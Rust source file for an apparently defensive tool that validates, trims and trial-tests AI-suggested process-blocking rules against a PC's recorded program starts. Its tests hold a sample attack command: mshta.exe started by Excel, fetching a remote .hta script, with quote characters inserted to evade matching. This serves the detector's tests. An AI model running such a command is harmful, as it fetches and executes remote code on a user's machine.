//! Rules that 403 learned from a case.
//!
//! An AI may suggest what a rule looks for, but not whether it is used. A rule
//! is a short list of plain text matches, and it is only kept when it catches
//! the program it came from and none of the normal program starts that this PC
//! recorded. It can only freeze a program, and the person can undo that.

use super::store::Start;
use common::guard::RuleConditions;
use common::process_file_name;

/// With fewer recorded starts than this, a clean test says little.
pub(crate) const MIN_TEST_STARTS: u64 = 200;
const MAX_PIECES: usize = 4;
const MIN_PIECE_CHARS: usize = 4;
/// All pieces together, so that a rule can't rest on one short word.
const MIN_COMMAND_CHARS: usize = 10;
const MAX_CHARS: usize = 200;

/// The parts of a program start that a rule can look at.
#[derive(Debug, Clone, Copy)]
pub(crate) struct Seen<'a> {
    pub path: &'a str,
    pub parent: &'a str,
    pub command: &'a str,
    pub sha256: Option<&'a str>,
}

/// Lowercase, without the quotes and marks that are used to split up words.
fn plain(text: &str) -> String {
    text.chars()
        .filter(|ch| !matches!(ch, '"' | '\'' | '^' | '`'))
        .flat_map(char::to_lowercase)
        .collect()
}

fn same_name(rule: &str, path: &str) -> bool {
    process_file_name(rule).eq_ignore_ascii_case(process_file_name(path))
}

pub(crate) fn matches(rule: &RuleConditions, seen: Seen<'_>) -> bool {
    if *rule == RuleConditions::default() {
        return false;
    }
    let folder = |wanted: &String| {
        let path = plain(seen.path).replace('/', "\\");
        let folder = path.rsplit_once('\\').map_or("", |(folder, _)| folder);
        format!("{folder}\\").contains(&plain(wanted).replace('/', "\\"))
    };
    let command = plain(seen.command);
    rule.file_sha256.as_deref().is_none_or(|wanted| {
        seen.sha256
            .is_some_and(|sha| sha.eq_ignore_ascii_case(wanted))
    }) && rule
        .program
        .as_deref()
        .is_none_or(|wanted| same_name(wanted, seen.path))
        && rule
            .parent
            .as_deref()
            .is_none_or(|wanted| same_name(wanted, seen.parent))
        && rule.folder.as_ref().is_none_or(folder)
        && rule
            .command_contains
            .iter()
            .all(|piece| command.contains(&plain(piece)))
}

/// Trims a suggested rule, and says why when it can't be used.
pub(crate) fn tidy(suggested: &RuleConditions) -> Result<RuleConditions, String> {
    let text = |value: &Option<String>| {
        value
            .as_deref()
            .map(|value| super::evidence::clean(value, MAX_CHARS))
            .filter(|value| !value.is_empty())
    };
    let rule = RuleConditions {
        // The service adds file hashes itself. It never takes one from an AI.
        file_sha256: None,
        program: text(&suggested.program),
        parent: text(&suggested.parent),
        folder: text(&suggested.folder),
        command_contains: suggested
            .command_contains
            .iter()
            .map(|piece| super::evidence::clean(piece, MAX_CHARS))
            .filter(|piece| !piece.is_empty())
            .collect(),
    };
    if rule.command_contains.len() > MAX_PIECES {
        return Err(format!(
            "it looks for more than {MAX_PIECES} pieces of text"
        ));
    }
    if rule
        .command_contains
        .iter()
        .any(|piece| plain(piece).trim().chars().count() < MIN_PIECE_CHARS)
    {
        return Err("it looks for a piece of text that is too short".to_string());
    }
    let letters: usize = rule
        .command_contains
        .iter()
        .map(|piece| plain(piece).chars().count())
        .sum();
    if letters < MIN_COMMAND_CHARS {
        return Err("it says too little about the command".to_string());
    }
    if rule.program.is_none() && rule.parent.is_none() {
        return Err("it does not name a program".to_string());
    }
    Ok(rule)
}

/// Result of trying a rule on the starts that this PC recorded.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct Trial {
    pub tested: u64,
    pub matched: u64,
}

/// Starts with the same path and command as the case are the attack itself.
pub(crate) fn try_on(rule: &RuleConditions, case: Seen<'_>, starts: &[Start]) -> Trial {
    let mut trial = Trial {
        tested: 0,
        matched: 0,
    };
    for start in starts {
        if start.path == case.path && start.command == case.command {
            continue;
        }
        trial.tested += start.count;
        let seen = Seen {
            path: &start.path,
            parent: &start.parent,
            command: &start.command,
            sha256: None,
        };
        if matches(rule, seen) {
            trial.matched += start.count;
        }
    }
    trial
}

#[cfg(test)]
mod tests {
    use super::*;

    const MSHTA: Seen<'static> = Seen {
        path: r"C:\Windows\System32\mshta.exe",
        parent: "EXCEL.EXE",
        command: r#""mshta.exe" ht"tp://198.51.100.7/a.hta"#,
        sha256: Some("aa"),
    };

    fn rule(program: &str, pieces: &[&str]) -> RuleConditions {
        RuleConditions {
            program: Some(program.into()),
            command_contains: pieces.iter().map(ToString::to_string).collect(),
            ..RuleConditions::default()
        }
    }

    #[test]
    fn every_part_must_match() {
        let mut all = rule("MSHTA.exe", &["http://198.51.100.7"]);
        all.parent = Some("excel.exe".into());
        all.folder = Some(r"\windows\system32\".into());
        assert!(matches(&all, MSHTA));
        for broken in [
            RuleConditions {
                program: Some("wscript.exe".into()),
                ..all.clone()
            },
            RuleConditions {
                parent: Some("winword.exe".into()),
                ..all.clone()
            },
            RuleConditions {
                folder: Some(r"\temp\".into()),
                ..all.clone()
            },
            RuleConditions {
                command_contains: vec!["https://".into()],
                ..all.clone()
            },
            RuleConditions {
                file_sha256: Some("bb".into()),
                ..all.clone()
            },
        ] {
            assert!(!matches(&broken, MSHTA), "{broken:?}");
        }
        assert!(!matches(&RuleConditions::default(), MSHTA));
    }

    #[test]
    fn vague_rules_are_refused() {
        for (bad, why) in [
            (rule("mshta.exe", &[]), "too little"),
            (rule("mshta.exe", &["http"]), "too little"),
            (
                rule("mshta.exe", &["a", "http://198.51.100.7"]),
                "too short",
            ),
            (rule("", &["http://198.51.100.7"]), "name a program"),
            (rule("a.exe", &["12345678901"; 5]), "more than"),
        ] {
            let said = tidy(&bad).unwrap_err();
            assert!(said.contains(why), "{said}");
        }
        let mut hashed = rule("mshta.exe", &["http://198.51.100.7"]);
        hashed.file_sha256 = Some("cc".into());
        assert_eq!(tidy(&hashed).unwrap().file_sha256, None);
    }

    #[test]
    fn a_trial_counts_normal_starts_but_not_the_attack() {
        let start = |command: &str, count| Start {
            path: MSHTA.path.into(),
            parent: "explorer.exe".into(),
            command: command.into(),
            count,
        };
        let starts = [
            start(MSHTA.command, 4),
            start("mshta.exe http://intranet/help.hta", 3),
            start("mshta.exe C:\\Tools\\menu.hta", 2),
        ];
        let narrow = try_on(&rule("mshta.exe", &["198.51.100.7"]), MSHTA, &starts);
        assert_eq!(
            narrow,
            Trial {
                tested: 5,
                matched: 0
            }
        );
        let wide = try_on(&rule("mshta.exe", &["mshta.exe http://"]), MSHTA, &starts);
        assert_eq!(
            wide,
            Trial {
                tested: 5,
                matched: 3
            }
        );
    }
}
